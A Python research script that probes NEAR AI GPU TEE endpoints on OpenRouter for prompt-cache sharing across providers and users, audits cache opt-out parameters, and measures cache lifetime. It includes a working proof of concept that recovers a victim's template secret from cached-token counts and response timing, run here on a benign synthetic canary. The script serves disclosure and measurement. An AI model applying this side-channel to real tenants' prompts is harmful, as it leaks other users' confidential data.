"""NEAR AI GPU TEE Deep Forensics: Cross-Provider Check, Opt-Out Audit, Template-Secret Extraction PoC, & 4-Min Idle TTL.

Tests all 4 live `near-ai` GPU TEE endpoints on OpenRouter (`deepseek/deepseek-v4.1-flash-1017`,
`openai/gpt-oss-120b`, `qwen/qwen3.8-27b`, `z-ai/glm-5.3-flash`) along five axes:
1. Cross-account / cross-provider isolation on `openai/gpt-oss-120b` (`near-ai/fp4` <-> `venice/int4`,
   `coreweave/fp4`, `akashml/fp4`) — testing whether Venice's `gpt-oss-120b` routes through NEAR AI
   and whether two separate upstream accounts share GPU TEE KV cache!
2. All 4 NEAR AI TEE models: `user` header isolation (`alice` -> `bob`) & exact KV block granularity.
3. Opt-out / isolation parameter audit on `near-ai/fp8` (`qwen/qwen3.8-27b`):
   - `user` ("alice" vs "bob")
   - `prompt_cache_key` ("alice-key" vs "bob-key")
   - `cache_prompt: False`
   - `store: False`
   - `provider: {zdr: True}`
   - `temperature` (0.0 vs 0.9)
4. 3-trial Live Template-Secret Extraction PoC (synthetic benign canary):
   - Victim Alice sends `[~1,000-tok form header] + "STATUS_CODE: <SECRET>" + [~4,500-tok form suffix]`
     where `<SECRET>` is uniformly chosen from 4 candidates (`BENIGN`, `CRITICAL`, `REMISSION`, `PENDING`).
   - Attacker Bob (different `user` ID) probes all 4 candidates in randomized order, measuring BOTH
     `cached_tokens` AND pure streaming TTFT (timing-only extraction!).
5. Uncontaminated extended idle TTL inside the GPU TEE:
   - Seeds 2 independent fresh-nonce 6k-token prompts at t=0 and probes once at t=120s (2 min)
     and once at t=240s (4 min) with zero touches in between.

Usage:
    python experiments/nearai_tee_deep_forensics.py
"""
from __future__ import annotations

import datetime as dt
import json
import math
import os
import random
import secrets
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from llmverify import openrouter  # noqa: E402


def _get_key() -> str:
    k = os.environ.get("OPENROUTER_API_KEY")
    if k:
        return k.strip()
    return (Path.home() / ".config" / "openrouter" / "api-key").read_text().strip()


def _make_block(nonce: str, tag: str, n_lines: int) -> str:
    rng = random.Random(f"{nonce}:{tag}")
    words = ["quartz", "nebula", "prism", "glacier", "cipher", "vector", "meridian", "cobalt", "solstice", "lattice"]
    lines = [f"=== SECTION {tag} {nonce} ==="]
    for i in range(n_lines):
        lines.append(
            f"row={i:03d} id={nonce} tok={rng.getrandbits(40):010x} "
            f"zone={rng.choice(words)}-{rng.randint(100,999)} metric={rng.choice(words)}:{rng.randint(1000,9999)}"
        )
    return "\n".join(lines)


def _stream_probe(
    model: str,
    tag: str,
    prompt: str,
    key: str,
    *,
    extra: dict | None = None,
    zdr_flag: bool = False,
    temperature: float = 0.0,
    max_tokens: int = 4,
    timeout: int = 55,
) -> dict:
    prov: dict = {"order": [tag], "allow_fallbacks": False}
    if zdr_flag:
        prov["zdr"] = True
    body: dict = {
        "model": model,
        "messages": [{"role": "user", "content": prompt}],
        "temperature": temperature,
        "max_tokens": max_tokens,
        "stream": True,
        "stream_options": {"include_usage": True},
        "usage": {"include": True},
        "provider": prov,
    }
    if model != "openai/gpt-oss-120b":
        body["reasoning"] = {"enabled": False}
    else:
        body["max_tokens"] = 16
        body["reasoning"] = {"effort": "low"}
    if extra:
        body.update(extra)

    req = urllib.request.Request(
        "https://openrouter.ai/api/v1/chat/completions",
        data=json.dumps(body).encode("utf-8"),
        headers={
            "Authorization": f"Bearer {key}",
            "Content-Type": "application/json",
            "HTTP-Referer": "https://zoan.space/llm-verification/",
            "X-Title": "llm-verification-tee-forensics",
        },
        method="POST",
    )
    t0 = time.perf_counter()
    ttft_ms = None
    usage = None
    err_msg = None
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            for raw in resp:
                line = raw.decode("utf-8", errors="replace").strip()
                if not line.startswith("data:"):
                    continue
                payload = line[5:].strip()
                if payload == "[DONE]":
                    break
                try:
                    ev = json.loads(payload)
                except json.JSONDecodeError:
                    continue
                if "error" in ev:
                    err_msg = str(ev["error"])[:140]
                    break
                if ev.get("usage"):
                    usage = ev["usage"]
                choices = ev.get("choices") or []
                if choices and ttft_ms is None:
                    delta = choices[0].get("delta") or {}
                    if delta.get("content") or delta.get("reasoning"):
                        ttft_ms = round((time.perf_counter() - t0) * 1000.0, 1)
    except urllib.error.HTTPError as e:
        ms = round((time.perf_counter() - t0) * 1000.0, 1)
        return {"ok": False, "status": e.code, "err": e.read().decode("utf-8", errors="replace")[:140], "total_ms": ms, "cost": 0.0}
    except Exception as e:
        ms = round((time.perf_counter() - t0) * 1000.0, 1)
        return {"ok": False, "status": type(e).__name__, "err": str(e)[:140], "total_ms": ms, "cost": 0.0}

    total_ms = round((time.perf_counter() - t0) * 1000.0, 1)
    if err_msg:
        return {"ok": False, "status": "stream_err", "err": err_msg, "total_ms": total_ms, "cost": 0.0}
    u = usage or {}
    pt = int(u.get("prompt_tokens") or 0)
    cached = int(((u.get("prompt_tokens_details") or {}).get("cached_tokens")) or 0)
    return {
        "ok": True,
        "pt": pt,
        "cached": cached,
        "pct": round(100.0 * cached / max(1, pt), 1) if pt else 0.0,
        "ttft_ms": ttft_ms if ttft_ms is not None else total_ms,
        "total_ms": total_ms,
        "cost": float(u.get("cost") or 0.0),
    }


def main() -> None:
    key = _get_key()
    u0 = openrouter.usage_usd()
    cost_box = [0.0]

    # --- STEP 0: Seed 2 independent prompts for 120s (2 min) & 240s (4 min) uncontaminated idle TTL ---
    print("=== 0. Seeding 2 independent GPU-TEE (near-ai/fp8) extended TTL prompts (120s, 240s) ===")
    ttl_slots = []
    for target_s in (120, 240):
        nonce = secrets.token_hex(8)
        prompt = _make_block(nonce, f"TTL{target_s}", 115) + "\nReply OK."
        r = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", prompt, key, extra={"user": f"alice-ext-{target_s}"})
        cost_box[0] += r.get("cost", 0.0)
        ttl_slots.append({"target_delay_s": target_s, "prompt": prompt, "t0": time.perf_counter(), "cold": r, "warm": None})
        print(f"  seeded TTL-{target_s}s: cold={r.get('cached')}/{r.get('pt')} ({r.get('ttft_ms')}ms)")

    def _poll_ttl() -> None:
        now = time.perf_counter()
        for s in ttl_slots:
            if s["warm"] is None and (now - s["t0"]) >= s["target_delay_s"]:
                actual = round(now - s["t0"], 1)
                w = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", s["prompt"], key, extra={"user": f"bob-ext-{s['target_delay_s']}"})
                cost_box[0] += w.get("cost", 0.0)
                s["actual_delay_s"] = actual
                s["warm"] = w
                print(
                    f"  [EXTENDED TEE TTL @ {actual:5.1f}s] near-ai/fp8: "
                    f"warm={w.get('cached')}/{w.get('pt')} ({w.get('pct')}%, {w.get('ttft_ms')}ms vs cold {s['cold'].get('ttft_ms')}ms)"
                )

    # --- STEP 1: Cross-provider / cross-account check on openai/gpt-oss-120b (`near-ai/fp4` <-> `venice/int4`!) ---
    print("\n=== 1. Cross-Provider Check on openai/gpt-oss-120b (`near-ai/fp4` <-> `venice/int4`, `coreweave`, `akashml`) ===")
    cross_pairs = [
        ("gptoss_nearai_to_venice", "openai/gpt-oss-120b", "near-ai/fp4", "venice/int4"),
        ("gptoss_venice_to_nearai", "openai/gpt-oss-120b", "venice/int4", "near-ai/fp4"),
        ("gptoss_nearai_to_venice_repro", "openai/gpt-oss-120b", "near-ai/fp4", "venice/int4"),
        ("gptoss_nearai_to_coreweave", "openai/gpt-oss-120b", "near-ai/fp4", "coreweave/fp4"),
        ("gptoss_nearai_to_akashml", "openai/gpt-oss-120b", "near-ai/fp4", "akashml/fp4"),
    ]
    cross_results = []
    for label, model, a, b in cross_pairs:
        _poll_ttl()
        p = _make_block(secrets.token_hex(8), label, 75) + "\nReply OK."
        r1 = _stream_probe(model, a, p, key)
        time.sleep(0.35)
        r2 = _stream_probe(model, b, p, key)
        time.sleep(0.35)
        r3 = _stream_probe(model, a, p, key)
        cost_box[0] += r1.get("cost", 0) + r2.get("cost", 0) + r3.get("cost", 0)
        bleed = bool(r1.get("ok") and r2.get("ok") and r2["cached"] >= 500 and r1["cached"] < 256)
        self_c = bool(r3.get("ok") and r3["cached"] >= 500)
        status = "CROSS_ACCOUNT_TEE_BLEED!" if bleed else ("ISOLATED" if self_c else f"NO_CACHE({r1.get('status')}/{r2.get('status')})")
        print(f"  {label:30s} A1={r1.get('cached')}/{r1.get('pt')}({r1.get('ttft_ms')}ms) -> B={r2.get('cached')}/{r2.get('pt')}({r2.get('pct')}%, {r2.get('ttft_ms')}ms) | A2={r3.get('cached')} => {status}")
        cross_results.append({"label": label, "model": model, "a": a, "b": b, "a1": r1, "b_cross": r2, "a2_self": r3, "status": status})

    # --- STEP 2: All 4 NEAR AI GPU TEE models — user isolation + block granularity ---
    print("\n=== 2. All 4 NEAR AI GPU TEE Models: user=alice->bob & Block Granularity ===")
    all_four = [
        ("qwen/qwen3.8-27b", "near-ai/fp8"),
        ("deepseek/deepseek-v4.1-flash-1017", "near-ai"),
        ("openai/gpt-oss-120b", "near-ai/fp4"),
        ("z-ai/glm-5.3-flash", "near-ai/fp8"),
    ]
    four_results = []
    for model, tag in all_four:
        _poll_ttl()
        cached_counts = []
        trials = []
        for sz in (60, 77, 93):
            p = _make_block(secrets.token_hex(8), f"M{sz}", sz) + "\nReply OK."
            ra = _stream_probe(model, tag, p, key, extra={"user": f"alice-{sz}"})
            time.sleep(0.35)
            rb = _stream_probe(model, tag, p, key, extra={"user": f"bob-{sz}"})
            cost_box[0] += ra.get("cost", 0) + rb.get("cost", 0)
            if rb.get("ok") and rb["cached"] >= 500:
                cached_counts.append(rb["cached"])
            trials.append({"n_lines": sz, "alice": ra, "bob": rb})
        gcd_blk = math.gcd(*cached_counts) if cached_counts else None
        hit_n = len(cached_counts)
        pcts = [t["bob"].get("pct") for t in trials if t["bob"].get("ok")]
        print(f"  {model:35s} @ {tag:12s} | hits={hit_n}/3 | pcts={pcts} | cached={cached_counts} | block_gcd={gcd_blk}")
        four_results.append({"model": model, "tag": tag, "hits": hit_n, "cached_counts": cached_counts, "block_gcd": gcd_blk, "trials": trials})

    # --- STEP 3: Opt-out parameter audit on near-ai/fp8 (qwen3.8-27b) ---
    print("\n=== 3. Opt-Out Parameter Audit on near-ai/fp8 (`qwen/qwen3.8-27b`) ===")
    optout_cases = [
        ("prompt_cache_key_distinct", {"prompt_cache_key": "alice-vault-key-001", "user": "alice"}, {"prompt_cache_key": "bob-vault-key-999", "user": "bob"}, False, 0.0, 0.0),
        ("cache_prompt_false", {"cache_prompt": False, "user": "alice"}, {"cache_prompt": False, "user": "bob"}, False, 0.0, 0.0),
        ("store_false", {"store": False, "user": "alice"}, {"store": False, "user": "bob"}, False, 0.0, 0.0),
        ("openrouter_zdr_true", {"user": "alice"}, {"user": "bob"}, True, 0.0, 0.0),
        ("different_temperature", {"user": "alice"}, {"user": "bob"}, False, 0.0, 0.9),
    ]
    optout_results = []
    for name, ex_a, ex_b, zdr_f, t_a, t_b in optout_cases:
        _poll_ttl()
        p = _make_block(secrets.token_hex(8), name, 90) + "\nReply OK."
        ra = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", p, key, extra=ex_a, zdr_flag=zdr_f, temperature=t_a)
        time.sleep(0.35)
        rb = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", p, key, extra=ex_b, zdr_flag=zdr_f, temperature=t_b)
        cost_box[0] += ra.get("cost", 0) + rb.get("cost", 0)
        bleed = bool(ra.get("ok") and rb.get("ok") and rb["cached"] >= 500 and ra["cached"] < 256)
        status = "IGNORED_STILL_BLEEDS" if bleed else ("ISOLATED_HONORED" if (ra.get("ok") and rb.get("ok")) else f"ERR({ra.get('status')}/{rb.get('status')})")
        print(f"  {name:28s} | alice={ra.get('cached')}/{ra.get('pt')}({ra.get('ttft_ms')}ms) -> bob={rb.get('cached')}/{rb.get('pt')}({rb.get('pct')}%, {rb.get('ttft_ms')}ms) => {status}")
        optout_results.append({"name": name, "alice": ra, "bob": rb, "bleeds": bleed, "status": status})

    # --- STEP 4: 3-Trial Live Template-Secret Extraction PoC inside GPU TEE (near-ai/fp8) ---
    print("\n=== 4. 3-Trial Live Template-Secret Extraction PoC Inside GPU TEE (`near-ai/fp8`) ===")
    candidates = ["BENIGN", "CRITICAL", "REMISSION", "PENDING"]
    extraction_trials = []
    hits_by_cache = 0
    hits_by_timing = 0
    for trial in range(1, 4):
        _poll_ttl()
        nonce = secrets.token_hex(8)
        header = _make_block(nonce, "HDR", 28)   # ~1,100 tokens
        suffix = _make_block(nonce, "SFX", 125)  # ~5,000 tokens
        secret = random.SystemRandom().choice(candidates)

        def _render(cand: str) -> str:
            return f"{header}\n\nCONFIDENTIAL_TRIAGE_RESULT_CODE: {cand}\n\n{suffix}\n\nReply OK."

        # Victim Alice sends the form containing the secret
        alice_r = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", _render(secret), key, extra={"user": f"alice-victim-{trial}"})
        cost_box[0] += alice_r.get("cost", 0.0)
        time.sleep(0.4)

        # Attacker Bob probes all 4 candidates in randomized order!
        order = candidates[:]
        random.SystemRandom().shuffle(order)
        probes = []
        for cand in order:
            br = _stream_probe("qwen/qwen3.8-27b", "near-ai/fp8", _render(cand), key, extra={"user": f"bob-attacker-{trial}-{cand}"})
            cost_box[0] += br.get("cost", 0.0)
            probes.append({"candidate": cand, "is_secret": cand == secret, **br})
            time.sleep(0.25)

        ok_probes = [p for p in probes if p.get("ok")]
        # Attacker guesses the candidate with MAXIMUM cached_tokens, AND independently the candidate with MINIMUM TTFT!
        guess_cache = max(ok_probes, key=lambda x: x["cached"])["candidate"] if ok_probes else None
        guess_timing = min(ok_probes, key=lambda x: x["ttft_ms"])["candidate"] if ok_probes else None
        ok_c = guess_cache == secret
        ok_t = guess_timing == secret
        hits_by_cache += int(ok_c)
        hits_by_timing += int(ok_t)

        summary_str = " | ".join(
            f"{'*' if p['is_secret'] else ''}{p['candidate']}:{p.get('cached')}/{p.get('pt')}({p.get('ttft_ms')}ms)"
            for p in probes
        )
        print(f"  trial {trial} true={secret:9s} | cache_guess={str(guess_cache):9s}({'OK' if ok_c else 'MISS'}) | timing_guess={str(guess_timing):9s}({'OK' if ok_t else 'MISS'})")
        print(f"    {summary_str}")
        extraction_trials.append({
            "trial": trial,
            "true_secret": secret,
            "probe_order": order,
            "alice": alice_r,
            "bob_probes": probes,
            "guess_by_cached_tokens": guess_cache,
            "guess_by_ttft_only": guess_timing,
            "extracted_by_cache": ok_c,
            "extracted_by_timing_only": ok_t,
        })

    print(f"  => Template-Secret Extraction Accuracy: cached_tokens={hits_by_cache}/3, timing_only={hits_by_timing}/3")

    # Wait out remaining extended TTL checkpoints (120s and 240s)
    print("\n=== 5. Waiting for remaining extended TTL checkpoints (120s & 240s) ===")
    while any(s["warm"] is None for s in ttl_slots):
        _poll_ttl()
        rem = [s["target_delay_s"] - (time.perf_counter() - s["t0"]) for s in ttl_slots if s["warm"] is None]
        if rem:
            time.sleep(min(3.0, max(0.3, min(rem))))

    u1 = openrouter.usage_usd()
    out = {
        "generated_utc": dt.datetime.now(dt.timezone.utc).isoformat(),
        "reported_cost_usd": round(cost_box[0], 5),
        "openrouter_delta_usd": round(u1 - u0, 5) if (u0 is not None and u1 is not None) else None,
        "cross_provider_gptoss": cross_results,
        "all_four_nearai_models": four_results,
        "optout_parameter_audit": optout_results,
        "template_secret_extraction_poc": {
            "n_trials": len(extraction_trials),
            "hits_by_cached_tokens": hits_by_cache,
            "hits_by_timing_only": hits_by_timing,
            "trials": extraction_trials,
        },
        "extended_idle_ttl": [
            {
                "target_delay_s": s["target_delay_s"],
                "actual_delay_s": s.get("actual_delay_s"),
                "cold": s["cold"],
                "warm": s["warm"],
            }
            for s in ttl_slots
        ],
    }
    out_path = Path(__file__).resolve().parent / "results" / "nearai_tee_deep_forensics.json"
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(out, indent=2))
    print(f"\nSaved {out_path.name} (cost=${cost_box[0]:.4f}, OR delta=${(u1-u0) if (u0 and u1) else 0:.4f})")


if __name__ == "__main__":
    main()
